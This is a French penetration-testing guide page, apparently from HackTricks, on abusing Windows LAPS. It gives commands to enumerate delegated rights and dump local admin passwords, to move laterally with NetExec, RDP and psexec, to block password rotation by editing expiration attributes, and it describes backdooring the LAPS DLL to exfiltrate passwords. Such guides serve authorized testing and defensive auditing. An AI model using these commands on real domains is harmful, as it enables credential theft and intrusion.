# LAPS

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Informations de base

Il existe actuellement **2 variantes de LAPS** que vous pouvez rencontrer lors d’une évaluation :

- **Microsoft LAPS hérité** : stocke le mot de passe de l’administrateur local dans **`ms-Mcs-AdmPwd`** et l’heure d’expiration dans **`ms-Mcs-AdmPwdExpirationTime`**.
- **Windows LAPS** (intégré à Windows depuis les mises à jour d’avril 2023) : peut toujours émuler le mode hérité, mais en mode natif, il utilise les attributs **`msLAPS-*`** , prend en charge le **chiffrement des mots de passe**, l’**historique des mots de passe**, et la **sauvegarde du mot de passe DSRM** pour les contrôleurs de domaine.

LAPS est conçu pour gérer les **mots de passe des administrateurs locaux**, afin qu’ils soient **uniques, générés aléatoirement et fréquemment renouvelés** sur les ordinateurs joints au domaine. Si vous pouvez lire ces attributs, vous pouvez généralement **prendre le contrôle de l’hôte concerné en tant qu’administrateur local** . Dans de nombreux environnements, l’intérêt ne réside pas uniquement dans la lecture du mot de passe, mais aussi dans la découverte de **qui s’est vu déléguer l’accès** aux attributs de mot de passe.

### <span class="translation-source-anchor" id="legacy-microsoft-laps-attributes"></span>Attributs de Microsoft LAPS hérité

Dans les objets ordinateur du domaine, l’implémentation de Microsoft LAPS hérité entraîne l’ajout de deux attributs :<sup>[[1]](#references)</sup>

- **`ms-Mcs-AdmPwd`** : **mot de passe de l’administrateur en clair**
- **`ms-Mcs-AdmPwdExpirationTime`** : **heure d’expiration du mot de passe**

### <span class="translation-source-anchor" id="windows-laps-attributes"></span>Attributs de Windows LAPS

Windows LAPS natif ajoute plusieurs nouveaux attributs aux objets ordinateur :<sup>[[2]](#references)</sup>

- **`msLAPS-Password`** : bloc de mot de passe en clair, stocké au format JSON lorsque le chiffrement n’est pas activé
- **`msLAPS-PasswordExpirationTime`** : heure d’expiration planifiée
- **`msLAPS-EncryptedPassword`** : mot de passe actuel chiffré
- **`msLAPS-EncryptedPasswordHistory`** : historique des mots de passe chiffré
- **`msLAPS-EncryptedDSRMPassword`** / **`msLAPS-EncryptedDSRMPasswordHistory`** : données chiffrées du mot de passe DSRM pour les contrôleurs de domaine
- **`msLAPS-CurrentPasswordVersion`** : suivi des versions basé sur un GUID, utilisé par la logique plus récente de détection des restaurations (schéma de forêt Windows Server 2025)

Lorsque **`msLAPS-Password`** est lisible, sa valeur est un objet JSON contenant le nom du compte, l’heure de mise à jour et le mot de passe en clair, par exemple :<sup>[[2]](#references)</sup>

```json
{"n":"Administrator","t":"1d8161b41c41cde","p":"A6a3#7%..."}
```

### <span class="translation-source-anchor" id="check-if-activated"></span>Vérifier si activé

```bash
# Legacy Microsoft LAPS policy
reg query "HKLM\Software\Policies\Microsoft Services\AdmPwd" /v AdmPwdEnabled

dir "C:\Program Files\LAPS\CSE"
# Check if that folder exists and contains AdmPwd.dll

# Native Windows LAPS binaries / PowerShell module
Get-Command *Laps*
dir "$env:windir\System32\LAPS"

# Find GPOs that have "LAPS" or some other descriptive term in the name
Get-DomainGPO | ? { $_.DisplayName -like "*laps*" } | select DisplayName, Name, GPCFileSysPath | fl

# Legacy Microsoft LAPS-enabled computers (any Domain User can usually read the expiration attribute)
Get-DomainObject -SearchBase "LDAP://DC=sub,DC=domain,DC=local" |
  ? { $_."ms-mcs-admpwdexpirationtime" -ne $null } |
  select DnsHostname

# Native Windows LAPS-enabled computers
Get-DomainObject -LDAPFilter '(|(msLAPS-PasswordExpirationTime=*)(msLAPS-EncryptedPassword=*)(msLAPS-Password=*))' |
  select DnsHostname
```

## <span class="translation-source-anchor" id="laps-password-access"></span>Accès au mot de passe LAPS

Vous pouvez **télécharger la stratégie LAPS brute** depuis `\\dc\SysVol\domain\Policies\{4A8A4E8E-929F-401A-95BD-A7D40E0976C8}\Machine\Registry.pol` puis utiliser **`Parse-PolFile`** du package [**GPRegistryPolicyParser**](https://github.com/PowerShell/GPRegistryPolicyParser) pour convertir ce fichier dans un format lisible par un humain.

### <span class="translation-source-anchor" id="legacy-microsoft-laps-powershell-cmdlets"></span>Applets de commande PowerShell de l’ancien Microsoft LAPS

Si le module LAPS historique est installé, les applets de commande suivantes sont généralement disponibles :

```bash
Get-Command *AdmPwd*

CommandType     Name                                               Version    Source
-----------     ----                                               -------    ------
Cmdlet          Find-AdmPwdExtendedRights                          5.0.0.0    AdmPwd.PS
Cmdlet          Get-AdmPwdPassword                                 5.0.0.0    AdmPwd.PS
Cmdlet          Reset-AdmPwdPassword                               5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdAuditing                                 5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdComputerSelfPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdReadPasswordPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdResetPasswordPermission                  5.0.0.0    AdmPwd.PS
Cmdlet          Update-AdmPwdADSchema                              5.0.0.0    AdmPwd.PS

# List who can read the LAPS password of the given OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Read the password
Get-AdmPwdPassword -ComputerName wkstn-2 | fl
```

### <span class="translation-source-anchor" id="windows-laps-powershell-cmdlets"></span>Applets de commande PowerShell de Windows LAPS

Windows LAPS natif est fourni avec un nouveau module PowerShell et de nouvelles applets de commande :

```bash
Get-Command *Laps*

# Discover who has extended rights over the OU
Find-LapsADExtendedRights -Identity Workstations

# Read a password from AD
Get-LapsADPassword -Identity wkstn-2 -AsPlainText

# Include password history if encryption/history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory

# Query DSRM password from a DC object
Get-LapsADPassword -Identity dc01.contoso.local -AsPlainText

# Use alternate credentials for an authorized decryptor
$cred = Get-Credential CONTOSO\LAPSDecryptor
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -DecryptionCredential $cred
```

Quelques détails opérationnels sont importants ici :<sup>[[3]](#references)</sup>

- **`Get-LapsADPassword`** gère automatiquement **l’ancien LAPS**, **Windows LAPS en texte clair** et **Windows LAPS chiffré**.
- Si le mot de passe est chiffré et que vous pouvez le **lire** , mais pas le **déchiffrer** , l’applet de commande renvoie des métadonnées telles que **`Source`**, **`DecryptionStatus`**, et **`AuthorizedDecryptor`** , même si elle ne peut pas renvoyer le mot de passe en texte clair.
- Avec **Windows LAPS chiffré**, les autorisations de **lecture** et de **déchiffrement** sont **distinctes**. L’accès en lecture à l’OU ou à l’objet ne signifie pas automatiquement que vous pouvez déchiffrer **`msLAPS-EncryptedPassword`**.
- L’**historique des mots de passe** n’est disponible que lorsque le **chiffrement Windows LAPS** est activé.
- Sur les contrôleurs de domaine, la source renvoyée peut être **`EncryptedDSRMPassword`**.

C’est utile lors d’une évaluation, car le champ **`AuthorizedDecryptor`** indique **pour quel utilisateur ou groupe le blob a été chiffré**, ce qui transforme souvent l’échec de la lecture d’un mot de passe en une nouvelle cible d’escalade de privilèges.

### PowerView / LDAP

**PowerView** peut également servir à déterminer **qui peut lire le mot de passe et le récupérer** :

```bash
# Legacy Microsoft LAPS: find principals with rights over the OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Legacy Microsoft LAPS: read the password directly from LDAP
Get-DomainObject -Identity wkstn-2 -Properties ms-Mcs-AdmPwd,ms-Mcs-AdmPwdExpirationTime

# Native Windows LAPS clear-text mode
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password,msLAPS-PasswordExpirationTime
```

Si **`msLAPS-Password`** est lisible, analysez le JSON renvoyé et extrayez **`p`** pour obtenir le mot de passe et **`n`** pour obtenir le nom du compte administrateur local géré.

```bash
# Extract both the password and the real managed account name
$laps = (Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password)."msLAPS-Password" | ConvertFrom-Json
$laps.n
$laps.p
```

Ce champ **`n`** est important dans les déploiements récents, car la **gestion automatique des comptes de Windows LAPS** peut cibler un **compte personnalisé** plutôt que le compte intégré **`Administrator`**, et les systèmes récents **Windows 11 24H2 / Windows Server 2025** peuvent même **attribuer un nom aléatoire** à ce compte.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="linux--remote-tooling"></span>Linux / outils distants

Les outils récents prennent en charge à la fois l’ancien Microsoft LAPS et Windows LAPS.

```bash
# NetExec / CrackMapExec lineage: dump LAPS values over LDAP
nxc ldap 10.10.10.10 -u user -p password -M laps

# Filter to a subset of computers
nxc ldap 10.10.10.10 -u user -p password -M laps -o COMPUTER='WKSTN-*'

# Use read LAPS access to authenticate to hosts at scale
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps

# If the local admin name is not Administrator
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps customadmin

# Legacy Microsoft LAPS with bloodyAD
bloodyAD --host 10.10.10.10 -d contoso.local -u user -p 'Passw0rd!' \
  get search --filter '(ms-mcs-admpwdexpirationtime=*)' \
  --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime
```

Notes:

- Les versions récentes de **NetExec** prennent en charge **`ms-Mcs-AdmPwd`**, **`msLAPS-Password`** et **`msLAPS-EncryptedPassword`**.
- **`pyLAPS`** reste utile pour **l’ancien Microsoft LAPS** depuis Linux, mais ne cible que **`ms-Mcs-AdmPwd`**.
- Les outils multiplateformes plus récents, tels que **`LAPS4LINUX`**, les outils basés sur **`dpapi-ng`** et les workflows récents de **NetExec** , peuvent également gérer le **LAPS natif de Windows** depuis des hôtes non Windows.
- Si l’environnement utilise **Windows LAPS avec chiffrement**, une simple lecture LDAP ne suffit pas ; vous devez également être un **décrypteur autorisé** (ou disposer d’éléments de déchiffrement équivalents, tels que les éléments de la clé racine DPAPI-NG du domaine hors ligne).<sup>[[5]](#references)</sup>
- Sous **Windows 11 24H2 / Windows Server 2025**, ne partez pas du principe que le compte administrateur local géré est toujours **`Administrator`**. La gestion automatique des comptes peut créer un compte personnalisé et, en option, en rendre le nom aléatoire. Il faut donc d’abord découvrir le nom du compte via **`n`** / **`Account`** avant d’utiliser **`--laps`** à grande échelle.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="directory-synchronization-abuse"></span>Abus de la synchronisation d’annuaire

Si vous disposez de droits de **synchronisation d’annuaire** au niveau du domaine plutôt que d’un accès direct en lecture sur chaque objet ordinateur, LAPS peut tout de même présenter un intérêt.

La combinaison de **`DS-Replication-Get-Changes`** avec **`DS-Replication-Get-Changes-In-Filtered-Set`** ou **`DS-Replication-Get-Changes-All`** peut servir à synchroniser des attributs **confidentiels / filtrés pour les RODC** , tels que l’ancien attribut **`ms-Mcs-AdmPwd`**. BloodHound modélise cela sous le nom **`SyncLAPSPassword`**. Consultez [DCSync](dcsync.md) pour en savoir plus sur les droits de réplication.

## LAPSToolkit

[LAPSToolkit](https://github.com/leoloobeek/LAPSToolkit) facilite l’énumération de LAPS à l’aide de plusieurs fonctions.<sup>[[6]](#references)</sup>\
L’une d’elles consiste à analyser **`ExtendedRights`** pour repérer **tous les ordinateurs sur lesquels LAPS est activé.** Cela permet d’identifier précisément les **groupes** auxquels a été **déléguée la lecture des mots de passe LAPS**, qui sont souvent des utilisateurs appartenant à des groupes protégés.\
Un **compte** qui a **joint un ordinateur** à un domaine reçoit `All Extended Rights` sur cet hôte, et ce droit permet au **compte** de **lire les mots de passe**. L’énumération peut révéler un compte utilisateur capable de lire le mot de passe LAPS d’un hôte. Cela peut nous aider à **cibler des utilisateurs AD précis** capables de lire les mots de passe LAPS.

```bash
# Get groups that can read passwords
Find-LAPSDelegatedGroups

OrgUnit                                           Delegated Groups
-------                                           ----------------
OU=Servers,DC=DOMAIN_NAME,DC=LOCAL                DOMAIN_NAME\Domain Admins
OU=Workstations,DC=DOMAIN_NAME,DC=LOCAL           DOMAIN_NAME\LAPS Admin

# Checks the rights on each computer with LAPS enabled for any groups
# with read access and users with "All Extended Rights"
Find-AdmPwdExtendedRights
ComputerName                Identity                    Reason
------------                --------                    ------
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\Domain Admins   Delegated
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\LAPS Admins     Delegated

# Get computers with LAPS enabled, expiration time and the password (if you have access)
Get-LAPSComputers
ComputerName                Password       Expiration
------------                --------       ----------
DC01.DOMAIN_NAME.LOCAL      j&gR+A(s976Rf% 12/10/2022 13:24:41
```

## <span class="translation-source-anchor" id="dumping-laps-passwords-with-netexec--crackmapexec"></span>Extraction des mots de passe LAPS avec NetExec / CrackMapExec

Si vous ne disposez pas d’un PowerShell interactif, vous pouvez exploiter ce privilège à distance via LDAP :

```bash
# Legacy syntax still widely seen in writeups
crackmapexec ldap 10.10.10.10 -u user -p password --kdcHost 10.10.10.10 -M laps

# Current project name / syntax
nxc ldap 10.10.10.10 -u user -p password -M laps
```

Cette commande extrait tous les secrets LAPS que l’utilisateur peut lire, ce qui vous permet de vous déplacer latéralement avec un autre mot de passe d’administrateur local.

## <span class="translation-source-anchor" id="using-laps-password"></span>Utiliser un mot de passe LAPS

```bash
xfreerdp /v:192.168.1.1:3389 /u:Administrator
Password: 2Z@Ae)7!{9#Cq

python psexec.py Administrator@web.example.com
Password: 2Z@Ae)7!{9#Cq
```

## <span class="translation-source-anchor" id="laps-persistence"></span>Persistance LAPS

### <span class="translation-source-anchor" id="expiration-date"></span>Date d’expiration

Une fois administrateur, il est possible **d’obtenir les mots de passe** et d’**empêcher** une machine de **mettre à jour** son **mot de passe** en **repoussant la date d’expiration dans le futur**.

Ancien Microsoft LAPS :

```bash
# Get expiration time
Get-DomainObject -Identity computer-21 -Properties ms-mcs-admpwdexpirationtime

# Change expiration time
## SYSTEM on the computer is needed
Set-DomainObject -Identity wkstn-2 -Set @{"ms-mcs-admpwdexpirationtime"="232609935231523081"}
```

Le LAPS natif de Windows utilise plutôt **`msLAPS-PasswordExpirationTime`** :

```bash
# Read the current expiration timestamp
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-PasswordExpirationTime

# Push the expiration into the future
Set-DomainObject -Identity wkstn-2 -Set @{"msLAPS-PasswordExpirationTime"="133801632000000000"}
```

> [!WARNING]
> Le mot de passe continuera d’être renouvelé si un **administrateur** utilise **`Reset-AdmPwdPassword`** / **`Reset-LapsPassword`**, ou si l’option **Ne pas autoriser une durée d’expiration du mot de passe supérieure à celle requise par la stratégie** est activée.

### <span class="translation-source-anchor" id="snapshot-rollback-caveat-on-newer-windows-laps"></span>Réserve concernant le retour à un instantané avec les versions récentes de Windows LAPS

Les anciennes méthodes de retour à un instantané ou à une image sont **moins fiables** contre les déploiements récents de **Windows LAPS** . Sur **Windows 11 24H2 / Windows Server 2025**, si le schéma de la forêt comprend **`msLAPS-CurrentPasswordVersion`** (**schéma de forêt Windows Server 2025**), le client compare un GUID mis en cache localement à la valeur stockée dans AD et **renouvelle immédiatement le mot de passe** lorsqu’un retour en arrière crée un **état incohérent**.

En pratique, cela signifie qu’une persistance fondée sur des instantanés ou les tentatives de rétablir un ancien mot de passe d’administrateur local connu peuvent rapidement échouer au lieu de durer jusqu’à la prochaine expiration normale.<sup>[[2]](#references)</sup>

Cette protection s’applique uniquement à **Windows LAPS adossé à AD** et dépend toujours de la capacité de la machine restaurée à **s’authentifier de nouveau auprès d’AD**. Si la machine ne peut plus communiquer avec AD, l’**historique des mots de passe** ou l’**accès aux sauvegardes AD** peut encore sauver la situation.

### <span class="translation-source-anchor" id="automatic-account-management-tamper-caveat"></span>Réserve concernant l’altération de la gestion automatique des comptes

Lorsque la **gestion automatique des comptes** est activée, Windows LAPS gère le cycle de vie du compte administrateur local géré. Les tentatives inattendues de renommer, de reconfigurer ou d’altérer de toute autre manière ce compte peuvent être rejetées avec **`STATUS_POLICY_CONTROLLED_ACCOUNT`** / **`ERROR_POLICY_CONTROLLED_ACCOUNT`**, ce qui rend moins fiable, sur les points de terminaison récents, toute persistance reposant sur la modification discrète du compte LAPS géré.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="recovering-historical-passwords-from-ad-backups"></span>Récupération des mots de passe historiques à partir des sauvegardes AD

Lorsque **le chiffrement Windows LAPS et l’historique des mots de passe** sont activés, les sauvegardes AD montées peuvent constituer une source supplémentaire de secrets. Si vous pouvez accéder à un instantané AD monté et utiliser le **mode de récupération**, vous pouvez consulter les anciens mots de passe stockés sans contacter un contrôleur de domaine actif.<sup>[[3]](#references)</sup>

```bash
# Query a mounted AD snapshot on port 50000
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -Port 50000 -RecoveryMode

# Historical entries if history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory -Port 50000 -RecoveryMode
```

Cela concerne principalement le **vol de sauvegardes AD**, l’**usage abusif de l’analyse forensique hors ligne** ou l’**accès aux supports de reprise après sinistre**.

### <span class="translation-source-anchor" id="backdoor"></span>Porte dérobée

Le code source d’origine de Microsoft LAPS hérité est disponible [ici](https://github.com/GreyCorbel/admpwd) ; il est donc possible d’ajouter une porte dérobée au code (par exemple dans la méthode `Get-AdmPwdPassword` du fichier `Main/AdmPwd.PS/Main.cs`) afin d’**exfiltrer les nouveaux mots de passe ou de les stocker quelque part**.

Compilez ensuite le nouveau fichier `AdmPwd.PS.dll` et téléversez-le sur la machine à l’emplacement `C:\Tools\admpwd\Main\AdmPwd.PS\bin\Debug\AdmPwd.PS.dll` (et modifiez son heure de modification).

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Introduction à Microsoft LAPS – Solution de mot de passe d’administrateur local](https://4sysops.com/archives/introduction-to-microsoft-laps-local-administrator-password-solution/)
- [2] [Extensions de schéma et de droits Windows LAPS pour Active Directory de Windows Server](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-technical-reference)
- [3] [Bien démarrer avec Windows LAPS et Active Directory de Windows Server](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory)
- [4] [Modes de gestion des comptes de Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-account-management-modes)
- [5] [Internes de LAPS 2.0 - Blog XPN Infosec](https://blog.xpnsec.com/lapsv2-internals/)
- [6] [LAPSToolkit - leoloobeek](https://github.com/leoloobeek/LAPSToolkit)

{{#include ../../banners/hacktricks-training.md}}
